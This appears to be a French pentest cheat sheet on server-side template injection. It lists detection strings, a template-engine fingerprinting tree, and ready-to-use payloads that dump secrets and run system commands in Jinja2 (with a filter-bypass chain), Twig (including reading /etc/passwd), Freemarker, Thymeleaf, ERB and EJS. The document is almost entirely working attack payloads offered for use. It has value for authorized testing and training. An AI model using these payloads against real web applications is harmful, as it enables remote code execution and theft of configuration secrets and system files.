# Server-Side Template Injection (SSTI)

> Références complètes : [PayloadsAllTheThings - SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) · [HackTricks - SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection)

## 1. Détection & Fingerprinting
```text
${{<%[%'"}}%\.
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
@(7*7)
```

Arbre rapide :
- `{{7*'7'}}` -> `7777777` = **Jinja2** (Python)
- `{{7*'7'}}` -> `49` = **Twig** (PHP)
- `${7*7}` -> `49` = **Freemarker / Thymeleaf / Velocity / EL** (Java)
- `<%= 7*7 %>` -> `49` = **ERB** (Ruby) / **EJS** (JS)

## 2. Jinja2 (Python / Flask)
```python
# Dump config / secrets
{{ config.items() }}
{{ self.__init__.__globals__.__builtins__ }}

# RCE via cycler / joiner / lipsum
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen('id').read() }}

# RCE via subclasses (si globals filtrés)
{{ ''.__class__.__mro__[1].__subclasses__() }}
# Chercher subprocess.Popen ou os._wrap_close
{{ ''.__class__.__base__.__subclasses__()[X].__init__.__globals__['sys'].modules['os'].popen('id').read() }}
```

### Bypass filtres Jinja2 (points, underscores, crochets)
```python
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')() }}
```

## 3. Twig (PHP)
```php
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ ['id']|filter('system') }}
{{ ['cat /etc/passwd']|map('system')|join }}
```

## 4. Freemarker / Pebble / Thymeleaf (Java)
```java
// Freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

// Thymeleaf (Spring)
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

## 5. ERB (Ruby) / EJS (Node.js)
```ruby
# ERB
<%= system('id') %>
<%= `id` %>
```
```javascript
// EJS
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>
```
